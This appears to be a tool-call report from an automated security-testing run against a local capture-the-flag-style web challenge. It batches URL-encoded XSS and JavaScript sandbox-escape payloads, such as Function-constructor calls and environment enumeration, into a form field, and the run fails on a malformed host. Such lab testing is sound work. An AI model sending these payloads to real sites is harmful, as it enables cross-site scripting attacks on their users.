# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4-4
- **Identifier**: js_env_enum_and_alt_calls
- **Call ID**: 3IcvyBRSfnL5TfnHypsJ1qrOjZa

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
https: auto
max-body-size: 2048
method: GET
packet: '\nPOST /page HTTP/1.1\nHost: 127.0.0.1:32781\nContent-Type: application/x-www-form-urlencoded\n\nsolution={{PATH}}\n'
paths: \ntypeof+alert\nprompt%28%27XSS%27%29\nconfirm%28%27XSS%27%29\nObject.getOwnPropertyNames%28this%29.join%28%27%2C%27%29\ntypeof+top\ntypeof+self\ntypeof+document\ntypeof+process\n%28function%28%29%7Breturn+this%7D%29%28%29\nthis.constructor%28%27alert%28%5C%22XSS%5C%22%29%27%29%28%29\nglobalThis.constructor%28%27alert%28%5C%22XSS%5C%22%29%27%29%28%29\n%28%27%27%2B%27%27%29.constructor%28%27return+alert%27%29%28%29%28%27XSS%27%29\n
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 1
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[error] Request #1 failed for '\ntypeof+alert\nprompt%28%27XSS%27%29\nconfirm%28%27XSS%27%29\nObject.getOwnPropertyNames%28this%29.join%28%27%2C%27%29\ntypeof+top\ntypeof+self\ntypeof+document\ntypeof+process\n%28function%28%29%7Breturn+this%7D%29%28%29\nthis.constructor%28%27alert%28%5C%22XSS%5C%22%29%27%29%28%29\nglobalThis.constructor%28%27alert%28%5C%22XSS%5C%22%29%27%29%28%29\n%28%27%27%2B%27%27%29.constructor%28%27return+alert%27%29%28%29%28%27XSS%27%29\n': extract url failed: empty hosts
[info] === Batch Request Summary ===
[info] Total: 1, Success: 0, Filtered: 0, Errors: 1
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3753328458.txt
[info] === Batch HTTP Request Results ===
Total Requests: 1
Successful: 0
Filtered: 0
Errors: 1

--- Request #1 [ERROR] ---
Path: \ntypeof+alert\nprompt%28%27XSS%27%29\nconfirm%28%27XSS%27%29\nObject.getOwnPropertyNames%28this%29.join%28%27%2C%27%29\ntypeof+top\ntypeof+self\ntypeof+document\ntypeof+process\n%28function%28%29%7Breturn+this%7D%29%28%29\nthis.constructor%28%27alert%28%5C%22XSS%5C%22%29%27%29%28%29\nglobalThis.constructor%28%27alert%28%5C%22XSS%5C%22%29%27%29%28%29\n%28%27%27%2B%27%27%29.constructor%28%27return+alert%27%29%28%29%28%27XSS%27%29\n
Error: extract url failed: empty hosts


[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      \ntypeof+alert\nprompt%28%27XSS%27%29\nconfir...   ERROR    -         
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
